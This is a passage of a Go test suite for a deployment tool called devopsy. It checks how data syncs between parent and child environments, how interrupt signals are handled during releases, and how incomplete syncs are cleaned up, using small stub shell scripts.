	compose := "shop-dev compose -f " + filepath.Join(s.root, "shop", "dev", "current", ".devopsy", "compose.yaml") + " --profile * "
	if docker, _ := s.logs(); !strings.Contains(docker, compose+"ps -a --format {{.Name}} {{.Service}} {{.State}} {{.ExitCode}} {{.Health}}\n"+compose+"down --remove-orphans\n") {
		t.Errorf("the failed first release's containers stay:\n%s", docker)
	}
	entries, _ := os.ReadDir(filepath.Join(s.root, "shop", "dev", "releases"))
	if out, code := s.run(nil, "@dev", "--status"); code != statusWarned || len(entries) != 1 || !strings.Contains(out, "release  warning: nothing live: "+entries[0].Name()+" failed\n         | see why:\n         | $ devopsy @dev --log\n") {
		t.Errorf("--status after a failed first release (%d):\n%s", code, out)
	}
	// The command it names copies as shown, a server in brackets quoted.
	if out, code := s.run(nil, "@devopsy@[::1]:22:dev", "--status"); code != statusWarned || !strings.Contains(out, "$ devopsy @'devopsy@[::1]:22:dev' --log\n") {
		t.Errorf("--status naming a server in brackets (%d):\n%s", code, out)
	}
	os.Remove(s.log + ".failimport")
	s.logs()
	out, code := s.run(nil, "@dev", "--release")
	if code != 0 || s.current("dev") == "" {
		t.Fatalf("the first release again (%d):\n%s", code, out)
	}
	if !strings.Contains(out, "finish child go: app db \n") {
		t.Errorf("finish child go ran without every labeled service up:\n%s", out)
	}
}

// A label from an inherited variable follows the parent's in the same
// sync: the re-sync writes the parent's variables into the child's
// pending file before its holder reads the labels, and moves it into
// shared/inherit.env on go. A failed copy leaves the child's file; a
// stale pending file, from a sync that wrote none this time, goes.
func TestSyncInheritedLabel(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	write(t, filepath.Join(s.dot, "config.yaml"), "project: shop\ndefaults:\n  mode: image\n  release: deploy\nenvironments:\n  prod: {inherit: [FAKE_DB]}\n  dev: {parent: prod}\n  solo: {}\n", 0o644)
	caps := filepath.Join(s.dot, "capabilities", "data")
	write(t, filepath.Join(caps, "export"), "#!/bin/sh\necho dump\n", 0o755)
	write(t, filepath.Join(caps, "import"), "#!/bin/sh\necho \"import $1: $(cat)\"\n", 0o755)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release"); code != 0 {
		t.Fatalf("dev (%d):\n%s", code, out)
	}
	childInherit := filepath.Join(s.root, "shop", "dev", "shared", "inherit.env")
	pending := filepath.Join(s.root, "shop", "dev", ".devopsy-sync.inherit.*")

	// The parent flips its database to stream: one --sync, no --inherit.
	write(t, filepath.Join(s.root, "shop", "prod", "shared", ".env"), "FAKE_DB=stream\n", 0o600)
	s.logs()
	out, code := s.run(nil, "@dev", "--sync", "--yes")
	if code != 0 || !strings.Contains(out, "import db: dump") || readString(childInherit) != "FAKE_DB='stream'\n" {
		t.Fatalf("flipped label (%d): %q\n%s", code, readString(childInherit), out)
	}
	if left, _ := filepath.Glob(pending); len(left) > 0 {
		t.Errorf("the pending file stays")
	}

	// Back to rsync, and the copy fails: the child keeps stream.
	write(t, filepath.Join(s.root, "shop", "prod", "shared", ".env"), "FAKE_DB=mnt+own\n", 0o600)
	if out, code := s.run([]string{"FAIL_RSYNC=23"}, "@dev", "--sync", "--yes"); code == 0 || readString(childInherit) != "FAKE_DB='stream'\n" {
		t.Errorf("failed copy (%d): %q\n%s", code, readString(childInherit), out)
	}
	// It left a partial copy, which a sync that completes clears.
	if out, code := s.run(nil, "@dev", "--sync", "--yes"); code != 0 {
		t.Fatalf("a complete sync (%d):\n%s", code, out)
	}

	// A stale pending file of another sync goes before the child reads its
	// labels (it would make db a stream here).
	write(t, filepath.Join(s.root, "shop", "dev", "shared", ".env"), "FAKE_DB=mnt+own\n", 0o600)
	// Another sync's (its own id), never read here, and gone once this
	// one finishes.
	stale := filepath.Join(s.root, "shop", "dev", remote.SyncInheritPending("1.2"))
	write(t, stale, "FAKE_DB='garbage'\n", 0o600)
	old := time.Now().Add(-2 * time.Hour)
	if err := os.Chtimes(stale, old, old); err != nil {
		t.Fatal(err)
	}
	if out, code := s.run(nil, "@dev", "--sync", "--yes"); code != 0 || strings.Contains(out, "garbage") {
		t.Errorf("stale pending (%d):\n%s", code, out)
	}
	if fileExists(stale) {
		t.Errorf("the stale pending file stays")
	}
	// Another sync's that is fresh (its holder waiting for the lock) is
	// never read or removed.
	fresh := filepath.Join(s.root, "shop", "dev", remote.SyncInheritPending("3.4"))
	write(t, fresh, "FAKE_DB='garbage'\n", 0o600)
	if out, code := s.run(nil, "@dev", "--sync", "--yes"); code != 0 || strings.Contains(out, "garbage") || !fileExists(fresh) {
		t.Errorf("another sync's fresh pending (%d):\n%s", code, out)
	}
	os.Remove(fresh)

	// --sync-exec gives the child's devopsy the pending file on one server,
	// from the child's directory the push knows (across servers the
	// child's --sync-child sets it from its own: TestSyncChild).
	show := filepath.Join(s.dot, "commands", "inheritfile")
	write(t, show, "#!/bin/sh\necho \"file=$DEVOPSY_INTERNAL_INHERIT_FILE\"\n", 0o755)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("dev with the command (%d):\n%s", code, out)
	}
	base := filepath.Join(s.root, "shop", "dev")
	push := []string{"DEVOPSY_SYNC_TO_DIR=" + filepath.Join(base, "current", ".devopsy"), "DEVOPSY_SYNC_TO_PROJECT=shop-dev", "DEVOPSY_SYNC_TO_BASE=" + base, remote.SyncIDEnv + "=1.2"}
	if out, code := s.run(push, "--sync-exec", "inheritfile"); code != 0 || !strings.Contains(out, "file="+stale+"\n") {
		t.Errorf("--sync-exec (%d):\n%s", code, out)
	}
}

// A sync that finds containers drops a first release's mark an earlier,
// failed sync left; its stops stay.
func TestSyncRecordStaleFirst(t *testing.T) {
	t.Parallel()
	cwd := filepath.Join(t.TempDir(), "current")
	if err := os.MkdirAll(cwd, 0o755); err != nil {
		t.Fatal(err)
	}
	write(t, filepath.Join(filepath.Dir(cwd), syncState), "first\nstop db release.1\n", 0o644)
	if err := startSyncState(cwd, false); err != nil {
		t.Fatal(err)
	}
	rec, ok := readSyncRecord(cwd)
	if !ok || rec.first || len(rec.stops) != 1 || rec.stops[0] != "db" {
		t.Errorf("record: %+v %v", rec, ok)
	}
}

// Without a terminal devopsy takes Ctrl-C (here SIGTERM) and a closed terminal's SIGHUP itself
// (interruptSignals), sent to its whole group as a terminal sends them: before the switch it
// ends the watched session, which cancels the release; during the run step it says the step
// goes on, and the release finishes. Its session has a connection of its own (Steered), so
// with a ControlMaster set (FAKE_SSH_MUX), whose mux client would end of the signal, the run
// step goes on all the same.
func TestReleaseInterrupt(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	interrupt := func(sig syscall.Signal, env string, args ...string) (string, int, time.Duration) {
		t.Helper()
		started := filepath.Join(t.TempDir(), "started")
		outFile, err := os.CreateTemp(t.TempDir(), "out")
		if err != nil {
			t.Fatal(err)
		}
		cmd := exec.Command(binary, args...)
		cmd.Dir = s.project
		cmd.Env = append(append([]string{}, s.env...), strings.Fields(env+"="+started)...)
		cmd.Stdin = strings.NewReader("")
		cmd.Stdout, cmd.Stderr = outFile, outFile
		cmd.SysProcAttr = &syscall.SysProcAttr{Setpgid: true}
		if err := cmd.Start(); err != nil {
			t.Fatal(err)
		}
		for start := time.Now(); ; {
			if _, err := os.Stat(started); err == nil {
				break
			}
			if time.Since(start) > startWait {
				_ = cmd.Process.Kill()
				t.Fatalf("never started:\n%s", readString(outFile.Name()))
			}
			time.Sleep(50 * time.Millisecond)
		}
		start := time.Now()
		_ = syscall.Kill(-cmd.Process.Pid, sig)
		_ = cmd.Wait()
		return readString(outFile.Name()), cmd.ProcessState.ExitCode(), time.Since(start)
	}
	for _, sig := range []syscall.Signal{syscall.SIGTERM, syscall.SIGHUP} {
		out, code, took := interrupt(sig, "FAKE_SLOW_PREPARE", "@slow", "--release", "--yes")
		if code != 130 || took > 15*time.Second || !strings.Contains(out, "devopsy: warning: interrupted: cancelling the release on @slow\n") || !strings.HasSuffix(out, "devopsy: error: interrupted: the release on @slow is cancelled, and nothing live changed there\n") || s.current("slow") != "" {
			t.Errorf("%v before the switch (%d, %s), current %q:\n%s", sig, code, took, s.current("slow"), out)
		}
	}
	// The switch is known from the server's log marker, which needs GNU
	// tail, as on every server (macOS here has none).
	if exec.Command("/bin/sh", "-c", "PATH=/usr/bin:/bin tail --version").Run() != nil {
		return
	}
	for _, c := range []struct {
		sig syscall.Signal
		env string
	}{{syscall.SIGTERM, "FAKE_SLOW_RUN"}, {syscall.SIGHUP, "FAKE_SSH_MUX=1 FAKE_SLOW_RUN"}} {
		out, code, _ := interrupt(c.sig, c.env, "@slow", "--release", "--yes")
		if code != 0 || !strings.Contains(out, "interrupted past the switch: the release on @slow goes on by itself") || !strings.Contains(out, "Ctrl-C again ends the session, not the release") || !strings.Contains(out, "deployed slowly") || s.current("slow") == "" {
			t.Errorf("%v during the run step, %s (%d), current %q:\n%s", c.sig, c.env, code, s.current("slow"), out)
		}
	}
	// A steered session whose ssh does not keep the ignores (here the operator's own
	// ControlPath, which comes before ControlPath=none, so ssh is a mux client; a Go program as
	// DEVOPSY_SSH_COMMAND or a ProxyJump through a hop that shares connections alike) ends of
	// the group's signal: past the switch, its 255 after the first interrupt is that
	// interrupt's end, 130 and no error, never a connection lost.
	wrapper := filepath.Join(t.TempDir(), "ssh")
	fake := remote.Quote(strings.TrimPrefix(s.env[0], "DEVOPSY_SSH_COMMAND="))
	write(t, wrapper, "#!/bin/sh\n[ \"$1\" != -G ] || exec "+fake+" \"$@\"\nexec "+fake+" -o ControlPath="+remote.Quote(filepath.Join(t.TempDir(), "cm"))+" \"$@\"\n", 0o755)
	out, code, _ := interrupt(syscall.SIGHUP, "FAKE_SSH_MUX=1 DEVOPSY_SSH_COMMAND="+wrapper+" FAKE_SLOW_RUN", "@slow", "--release", "--yes")
	if code != 130 || strings.Contains(out, "devopsy: error: ") {
		t.Errorf("SIGHUP during the run step, the operator's ControlPath first: %d, want 130, the interrupt's, and no error (never a failure said)\n%s", code, out)
	}
	// The step goes on by itself there: it ends, its words in the release's log, before the
	// test's directories go.
	deployed := func() bool {
		found := false
		_ = filepath.WalkDir(filepath.Join(s.root, "shop", "slow"), func(p string, d fs.DirEntry, err error) error {
			if err == nil && !d.IsDir() && strings.Contains(readString(p), "deployed slowly") {
				found = true
			}
			return nil
		})
		return found
	}
	for start := time.Now(); !deployed() && time.Since(start) < startWait; time.Sleep(50 * time.Millisecond) {
	}
}

// A second Ctrl-C in a sync's run step ends the session, as the first one's words say: the
// holder's ssh is gone once devopsy exited, the step going on by itself on the server. Its ssh
// ignores the signals devopsy takes (NoInterrupt), as OpenSSH keeps them, so only devopsy's
// own end of the session, waited for, ends it.
func TestSyncSecondInterruptEndsItsSession(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release"); code != 0 {
		t.Fatalf("dev's first release (%d):\n%s", code, out)
	}
	hold := filepath.Join(t.TempDir(), "hold")
	outFile, err := os.CreateTemp(t.TempDir(), "out")
	if err != nil {
		t.Fatal(err)
	}
	said := func() string { return readString(outFile.Name()) }
	cmd := exec.Command(binary, "@dev", "--sync", "--yes")
	cmd.Dir = s.project
	cmd.Env = append(append([]string{}, s.env...), "FAKE_DEPLOY_WAIT="+hold)
	cmd.Stdin = strings.NewReader("")
	cmd.Stdout, cmd.Stderr = outFile, outFile
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	var sessions []int
	// The step ends, and what the session left with it, before the test's directories go.
	defer func() {
		write(t, hold+".go", "", 0o644)
		if cmd.ProcessState == nil {
			_ = cmd.Process.Kill()
			_ = cmd.Wait()
		}
		for start := time.Now(); slices.ContainsFunc(sessions, alive) && time.Since(start) < startWait; time.Sleep(50 * time.Millisecond) {
		}
	}()
	for start := time.Now(); !fileExists(hold); time.Sleep(50 * time.Millisecond) {
		if time.Since(start) > startWait {
			t.Fatalf("the sync never reached its run step:\n%s", said())
		}
	}
	// The run step's session is the holder's: the one ssh devopsy still runs.
	kids, _ := exec.Command("pgrep", "-P", strconv.Itoa(cmd.Process.Pid)).Output()
	for _, k := range strings.Fields(string(kids)) {
		pid, _ := strconv.Atoi(k)
		sessions = append(sessions, pid)
	}
	if len(sessions) == 0 {
		t.Fatalf("no session under the sync in its run step:\n%s", said())
	}
	_ = cmd.Process.Signal(syscall.SIGINT)
	for start := time.Now(); !strings.Contains(said(), "Ctrl-C again ends the session, not the run step"); time.Sleep(50 * time.Millisecond) {
		if time.Since(start) > startWait {
			t.Fatalf("the first Ctrl-C never said the step goes on:\n%s", said())
		}
	}
	_ = cmd.Process.Signal(syscall.SIGINT)
	if _ = cmd.Wait(); cmd.ProcessState.ExitCode() != 130 {
		t.Fatalf("a second Ctrl-C in the run step: %d\n%s", cmd.ProcessState.ExitCode(), said())
	}
	// The session ends with devopsy: within SSHKillDelay and a moment, the step held all along.
	for start := time.Now(); slices.ContainsFunc(sessions, alive); time.Sleep(50 * time.Millisecond) {
		if time.Since(start) > remote.SSHKillDelay+3*time.Second {
			t.Fatalf("the session's ssh outlives devopsy after a second Ctrl-C (%v, the step still held: %v):\n%s", sessions, !fileExists(hold+".go"), said())
		}
	}
	// What the step was held for is checked: let go before the copy's case, which takes its
	// own time.
	write(t, hold+".go", "", 0o644)
	// During the copy, the second one ends the push's session at once, never after the
	// remote.SSHKillDelay its first one gave the push to end in order: here the push outlives
	// its grace, its export ignoring the end it is sent.
	t.Run("copy", func(t *testing.T) {
		s := newSyncSetup(t)
		started := filepath.Join(t.TempDir(), "started")
		write(t, filepath.Join(s.dot, "capabilities", "data", "export"), "#!/bin/sh\ntrap '' TERM\necho partial\ntouch \"$FAKE_STARTED\"\nexec sleep 20\n", 0o755)
		write(t, filepath.Join(s.dot, "capabilities", "data", "import"), "#!/bin/sh\ncat >/dev/null\n", 0o755)
		s.releaseProd(nil)
		if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
			t.Fatalf("release (%d):\n%s", code, out)
		}
		s.labels("FAKE_DB=stream+own")
		outFile, err := os.CreateTemp(t.TempDir(), "out")
		if err != nil {
			t.Fatal(err)
		}
		said := func() string { return readString(outFile.Name()) }
		cmd := exec.Command(binary, "@dev", "--sync", "--yes")
		cmd.Dir = s.project
		cmd.Env = append(append([]string{}, s.env...), "FAKE_STARTED="+started)
		cmd.Stdin = strings.NewReader("")
		cmd.Stdout, cmd.Stderr = outFile, outFile
		if err := cmd.Start(); err != nil {
			t.Fatal(err)
		}
		defer func() {
			if cmd.ProcessState == nil {
				_ = cmd.Process.Kill()
				_ = cmd.Wait()
			}
		}()
		for start := time.Now(); !fileExists(started); time.Sleep(50 * time.Millisecond) {
			if time.Since(start) > startWait {
				t.Fatalf("the export never started:\n%s", said())
			}
		}
		_ = cmd.Process.Signal(syscall.SIGINT)
		for start := time.Now(); !strings.Contains(said(), "stopping the copy from"); time.Sleep(10 * time.Millisecond) {
			if time.Since(start) > startWait {
				t.Fatalf("the first Ctrl-C never stopped the copy:\n%s", said())
			}
		}
		start := time.Now()
		_ = cmd.Process.Signal(syscall.SIGINT)
		_ = cmd.Wait()
		if took := time.Since(start); cmd.ProcessState.ExitCode() != 130 || took >= remote.SSHKillDelay*3/4 {
			t.Errorf("a second Ctrl-C during the copy: %d after %s\n%s", cmd.ProcessState.ExitCode(), took, said())
		}
	})
}

// A sync whose holder never decided (killed) leaves its files: whatever
// takes the lock next counts the data as a partial copy, which only a
// sync completes. A partial copy is never a parent.
func TestSyncSettle(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	write(t, filepath.Join(s.dot, "capabilities", "data", "finish"), "#!/bin/sh\n[ \"${FAIL_FINISH:-}\" != \"$1 $2\" ]\n", 0o755)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release"); code != 0 {
		t.Fatalf("release (%d):\n%s", code, out)
	}
	dev, prod := filepath.Join(s.root, "shop", "dev"), filepath.Join(s.root, "shop", "prod")
	write(t, filepath.Join(dev, remote.SyncStartedFile), "", 0o644)
	write(t, filepath.Join(dev, remote.SyncOpenFile("1.2")), "devopsy@one:prod 1.2\n", 0o644)
	// A stream's spool the killed sync left, dump-sized: the settle
	// removes it, as a finish would (review round 9).
	spool := remote.StreamSpool(dev, "db", "1.2")
	write(t, spool, "rows\n", 0o644)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code == 0 || !strings.Contains(out, "did not complete") {
		t.Errorf("a release after an undecided sync (%d):\n%s", code, out)
	}
	if out, code := s.run(nil, "@dev", "--rollback"); code == 0 || !strings.Contains(out, "left its files") || !fileExists(filepath.Join(dev, remote.SyncIncompleteFile)) || fileExists(filepath.Join(dev, remote.SyncStartedFile)) || fileExists(filepath.Join(dev, remote.SyncOpenFile("1.2"))) {
		t.Errorf("a rollback after an undecided sync (%d):\n%s", code, out)
	}
	if fileExists(spool) {
		t.Errorf("the settle of an undecided sync left its stream's spool %s", spool)
	}
	if code := remote.ParseMark(readString(filepath.Join(dev, remote.SyncIncompleteFile))).Code; code != remote.IncompleteSettled {
		t.Errorf("the mark of an undecided sync: %q", readString(filepath.Join(dev, remote.SyncIncompleteFile)))
	}

	// A partial copy is no parent.
	write(t, filepath.Join(prod, remote.SyncIncompleteFile), remote.IncompleteLine("2026-10-18 00:00:00", "x", remote.IncompleteCopy, "cut", ""), 0o644)
	if out, code := s.run(nil, "@dev", "--sync", "--yes"); code == 0 || !strings.Contains(out, "did not complete") {
		t.Errorf("a sync from a partial copy (%d):\n%s", code, out)
	}
	os.Remove(filepath.Join(prod, remote.SyncIncompleteFile))

	// A sync completes with its finish: one the project's finish child go
	// refuses marks the child, saying so, and nothing runs on it.
	if out, code := s.run([]string{"FAIL_FINISH=child go"}, "@dev", "--sync", "--yes"); code == 0 || !fileExists(filepath.Join(dev, remote.SyncIncompleteFile)) {
		t.Errorf("a failing finish child go (%d):\n%s", code, out)
	}
	if m := remote.ParseMark(readString(filepath.Join(dev, remote.SyncIncompleteFile))); m.Code != remote.IncompleteFinish || m.From != "devopsy@one:prod" || !strings.Contains(m.Why, "finish child go failed") {
		t.Errorf("the mark of a refused copy: %q", readString(filepath.Join(dev, remote.SyncIncompleteFile)))
	}
	if out, code := s.run(nil, "@dev", "--rollback"); code == 0 || !strings.Contains(out, "the copy completed, but the project's data capability refused it: finish child go failed") {
		t.Errorf("a rollback after a refused copy (%d):\n%s", code, out)
	}
	if out, code := s.run(nil, "@dev", "--status"); code != statusWarned || !strings.Contains(out, "from a sync that did not complete: the copy completed, but the project's data capability refused it") || !strings.Contains(out, "from @devopsy@one:prod)") {
		t.Errorf("--status after a refused copy (%d):\n%s", code, out)
	}
	if out, code := s.run(nil, "@dev", "--sync", "--yes"); code != 0 || fileExists(filepath.Join(dev, remote.SyncIncompleteFile)) {
		t.Fatalf("a sync completes it (%d):\n%s", code, out)
	}
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Errorf("a release after (%d):\n%s", code, out)
	}

	// An export after an undecided sync settles it first, so it warns that
	// the data is a partial copy, as it does for any mark: its shared lock
	// alone could not (settling takes it exclusively), and it exported a
	// half copy as the data, silently.
	write(t, filepath.Join(dev, remote.SyncStartedFile), "", 0o644)
	if _, errs, code := s.runIO(nil, nil, "@dev", "--export", "db"); code != 0 || !strings.Contains(errs, "this environment's data is from a sync that did not complete: exporting it anyway") || !fileExists(filepath.Join(dev, remote.SyncIncompleteFile)) || fileExists(filepath.Join(dev, remote.SyncStartedFile)) {
		t.Errorf("an export after an undecided sync (%d):\n%s", code, errs)
	}
}

// A settle makes a make line as an up does, on the image the current release gives it, never
// by starting the container an earlier release made on another (makeOpts): the old image would
// run under the current release.
func TestSyncSettleMakesAMakeLineOnTheCurrentImage(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("dev (%d):\n%s", code, out)
	}
	dev := filepath.Join(s.root, "shop", "dev")
	// The current release holds db on y@sha256:new; db's container, exited, is on y@sha256:old.
	write(t, filepath.Join(dev, s.current("dev"), "devopsy-compose.yaml"),
		"services:\n  \"db\":\n    labels:\n      \"devopsy.digest\": \"y@sha256:new\"\n", 0o644)
	containers := s.log + ".containers.shop-dev"
	write(t, containers, "db y@sha256:old\n", 0o644)
	write(t, s.log+".stopped.shop-dev", "db\n", 0o644)
	write(t, filepath.Join(dev, syncState), "make db\n", 0o644)
	s.logs()
	cmd := exec.Command(binary, "--sync-services", "settle")
	cmd.Dir = filepath.Join(dev, "current")
	cmd.Env = append(append([]string{}, s.env...), "COMPOSE_PROJECT_NAME=shop-dev", "PWD="+cmd.Dir)
	out, err := cmd.CombinedOutput()
	docker, _ := s.logs()
	if err != nil || slices.Contains(fakeDown(s, "shop-dev"), "db") {
		t.Fatalf("the settle of a make line (%v) left db down:\n%s\n%s", err, out, docker)
	}
	if got := readString(containers); !strings.Contains(got, "db y@sha256:new") || strings.Contains(docker, " start db") {
		t.Errorf("a settle made db, a make line whose container runs another image than the current release gives it, by starting it as it is (its container %q):\n%s\n%s", got, out, docker)
	}
}

// A sync's holder killed outright mid-copy (SIGKILL, a reboot) leaves its
// record (what its prepare stopped, as the sync's own), the claimed file
// with the copy's writers and no mark: the data may be anything from
// untouched to half the parent's. The next lock-taker's settle marks it
// and keeps what the holder stopped down, as a holder deciding on a cut
// copy would: the record's stop lines are no leftover of an operation
// that wrote nothing while the sync's files are there. An export of such
// an environment (its script settles no sync files) must not start them
// either.
func TestSyncSettleKeepsKilledHolderStopsDown(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release"); code != 0 {
		t.Fatalf("release (%d):\n%s", code, out)
	}
	dev := filepath.Join(s.root, "shop", "dev")
	record := filepath.Join(dev, ".devopsy-sync.services")
	killed := func() {
		write(t, record, "stop db sync.1\nstop app sync.1\nown 1.2 db\nown 1.2 app\n", 0o644)
		write(t, filepath.Join(dev, remote.SyncStartedFile), "devopsy@one:prod 1.2\n"+remote.WriterLine("db", 999999, "running")+"\n", 0o644)
		write(t, s.log+".stopped.shop-dev", "db\napp\n", 0o644)
		os.Remove(filepath.Join(dev, remote.SyncIncompleteFile))
		s.logs()
	}
	killed()
	out, code := s.run(nil, "@dev", "--rollback")
	docker, _ := s.logs()
	if code == 0 || !strings.Contains(out, "left its files") || !fileExists(filepath.Join(dev, remote.SyncIncompleteFile)) {
		t.Fatalf("a rollback after a killed holder (%d):\n%s\n%s", code, out, docker)
	}
	down := readString(s.log + ".stopped.shop-dev")
	if strings.Contains(docker, "shop-dev compose -f "+filepath.Join(dev, "current", ".devopsy", "compose.yaml")+" start ") || !strings.Contains(down, "db\n") || !strings.Contains(down, "app\n") {
		t.Errorf("the settle started what the killed holder stopped, on a copy that may be half the parent's (down: %q):\n%s\n%s", down, out, docker)
	}
	if rec := readString(record); !strings.Contains(rec, "stop db ") || !strings.Contains(rec, "stop app ") {
		t.Errorf("the record no longer names what stays down (the next sync's finish starts them):\n%q", rec)
	}

	// An export of the environment, before anything settled it.
	killed()
	s.labels("FAKE_DB=mnt+own\nFAKE_APP=mnt")
	defer s.labels("")
	_, errs, _ := s.runIO(nil, nil, "@dev", "--export", "db")
	docker, _ = s.logs()
	down = readString(s.log + ".stopped.shop-dev")
	if strings.Contains(docker, "shop-dev compose -f "+filepath.Join(dev, "current", ".devopsy", "compose.yaml")+" start ") || !strings.Contains(down, "db\n") || !strings.Contains(down, "app\n") {
		t.Errorf("an export started what the killed holder stopped (down: %q):\n%s\n%s", down, errs, docker)
	}
}

// The sync log, appended to by every sync whose session went, keeps its
// last lines once longer, as the holder's shell keeps them (remote's
// TestTrimSyncLogScript).
func TestTrimSyncLog(t *testing.T) {
	t.Parallel()
	path := filepath.Join(t.TempDir(), syncLog)
	write(t, path, strings.Repeat("x\n", remote.SyncLogLines+10)+"last\n", 0o644)
	trimSyncLog(path)
	data := readString(path)
	if n := strings.Count(data, "\n"); n != remote.SyncLogLines || !strings.HasSuffix(data, "last\n") {
		t.Errorf("%d lines, ends %q", n, data[len(data)-10:])
	}
	small := strings.Repeat("x\n", remote.SyncLogLines-1) + "small\n"
	write(t, path, small, 0o644)
	if trimSyncLog(path); readString(path) != small {
		t.Errorf("a log of %d lines changed", remote.SyncLogLines)
	}
}

// A write into the child claims the holder's gate first: once the holder
// closed it (deciding), nothing is written into what it restored.
//
// Not parallel: it sets SyncIDEnv (t.Setenv).
func TestClaimWrite(t *testing.T) {
	base := t.TempDir()
	t.Setenv(remote.SyncIDEnv, "100.7")
	if _, err := claimWrite(base); err == nil {
		t.Error("claimed with the gate closed")
	}
	// Another sync's gate (a write left over from an earlier one): the
	// gate's name is the id, so the rename alone decides, with no check
	// before it that another sync's gate could replace meanwhile.
	write(t, filepath.Join(base, remote.SyncOpenFile("200.8")), "vm1:prod 200.8\n", 0o644)
	if _, err := claimWrite(base); err == nil || fileExists(filepath.Join(base, remote.SyncStartedFile)) {
		t.Errorf("claimed another sync's gate: %v", err)
	}
	write(t, filepath.Join(base, remote.SyncOpenFile("100.7")), "vm1:prod 100.7\n", 0o644)
	if first, err := claimWrite(base); err != nil || !first || fileExists(filepath.Join(base, remote.SyncOpenFile("100.7"))) || !fileExists(filepath.Join(base, remote.SyncOpenFile("200.8"))) || readString(filepath.Join(base, remote.SyncStartedFile)) != "vm1:prod 100.7\n" {
		t.Errorf("first claim: %v", err)
	}
	// Later writes of the same sync: not the first (a reset wipes once).
	if first, err := claimWrite(base); err != nil || first {
		t.Errorf("second claim: %v, first %v", err, first)
	}
	// Writes record themselves in it; once the holder took it, a late one
	// is refused and leaves nothing.
	if err := recordWrite(base, remote.DoneLine("100.7")); err != nil || !strings.HasSuffix(readString(filepath.Join(base, remote.SyncStartedFile)), "\ndone 100.7\n") {
		t.Errorf("record: %v %q", err, readString(filepath.Join(base, remote.SyncStartedFile)))
	}
	if err := os.Rename(filepath.Join(base, remote.SyncStartedFile), filepath.Join(base, remote.SyncTakenFile)); err != nil {
		t.Fatal(err)
	}
	if err := recordWrite(base, remote.DoneLine("100.7")); !errors.Is(err, errDecided) || fileExists(filepath.Join(base, remote.SyncStartedFile)) {
		t.Errorf("a write after the take: %v", err)
	}
	if err := os.Rename(filepath.Join(base, remote.SyncTakenFile), filepath.Join(base, remote.SyncStartedFile)); err != nil {
		t.Fatal(err)
	}
	// The mark names the parent that wrote, and why; a later one keeps
	// its time and says its own why, unless told to keep it.
	mark := filepath.Join(base, remote.SyncIncompleteFile)
	write(t, mark, remote.IncompleteLine("2026-10-01 00:00:00", "x", remote.IncompleteCopy, "cut", ""), 0o644)
	if err := markIncomplete(base, "", remote.IncompleteFinish, "refused", "", true); err != nil || readString(mark) != "2026-10-01 00:00:00\tx\tcopy\tcut\t\n" {
		t.Errorf("kept mark %q (%v)", readString(mark), err)
	}
	if err := markIncomplete(base, "", remote.IncompleteFinish, "refused", "", false); err != nil || readString(mark) != "2026-10-01 00:00:00\tvm1:prod\tfinish\trefused\t\n" {
		t.Errorf("mark %q (%v)", readString(mark), err)
	}
	// An import's mark names its service. A sync's replaces it even when
	// told to keep one, its time kept: the data is partly a sync's from
	// then on, and only a sync clears it.
	write(t, mark, remote.IncompleteLine("2026-10-02 00:00:00", "db", remote.IncompleteImport, "cut", ""), 0o644)
	if err := markIncomplete(base, "", remote.IncompleteSettled, "killed", "", true); err != nil || readString(mark) != "2026-10-02 00:00:00\tvm1:prod\tsettled\tkilled\t\n" {
		t.Errorf("a sync's mark over an import's %q (%v)", readString(mark), err)
	}
	os.Remove(mark)
	if err := markIncomplete(base, "db", remote.IncompleteImport, "cut", "", false); err != nil || !strings.HasSuffix(readString(mark), "\tdb\timport\tcut\t\n") {
		t.Errorf("an import's mark %q (%v)", readString(mark), err)
	}
}

// A push whose child decided already (its gate closed: the holder gone
// on, a push that outlived its connection) writes nothing into it.
func TestSyncPushGateClosed(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release"); code != 0 {
		t.Fatalf("release (%d):\n%s", code, out)
	}
	s.logs()
	base := filepath.Join(s.root, "shop", "dev")
	// The push runs in the parent's project: here, the checkout's.
	for _, d := range []string{"db", "storage"} {
		if err := os.MkdirAll(filepath.Join(s.dot, "mnt", d), 0o755); err != nil {
			t.Fatal(err)
		}
	}
	env := []string{"DEVOPSY_SYNC_TO_DIR=" + filepath.Join(base, "current", ".devopsy"), "DEVOPSY_SYNC_TO_PROJECT=shop-dev", "DEVOPSY_SYNC_TO_BASE=" + base, "DEVOPSY_SYNC_FROM_TARGET=devopsy@one:prod"}
	out, code := s.run(env, "--sync-push")
	docker, _ := s.logs()
	if code == 0 || !strings.Contains(out, "the child's side ended already") || strings.Contains(docker, "rsync -a") || fileExists(filepath.Join(base, remote.SyncStartedFile)) {
		t.Errorf("a push into a decided child (%d):\n%s\n%s", code, out, docker)
	}
}

// What every server-side reader of a session shares: through until its
// end, or a silence.
func TestReadQuiet(t *testing.T) {
	t.Parallel()
	r, w, err := os.Pipe()
	if err != nil {
		t.Fatal(err)
	}
	defer r.Close()
	var got []byte
	go func() {
		_, _ = w.Write([]byte("a"))
		time.Sleep(100 * time.Millisecond)
		_, _ = w.Write([]byte("b"))
	}()
	start := time.Now()
	silent, err := readQuiet(r, 300*time.Millisecond, func(b []byte) error { got = append(got, b...); return nil })
	if !silent || err != nil || string(got) != "ab" || time.Since(start) < 350*time.Millisecond {
		t.Errorf("silence: %v %v %q after %s", silent, err, got, time.Since(start))
	}
	w.Close()
	silent, err = readQuiet(strings.NewReader("c"), 0, func([]byte) error { return nil })
	if silent || err != nil {
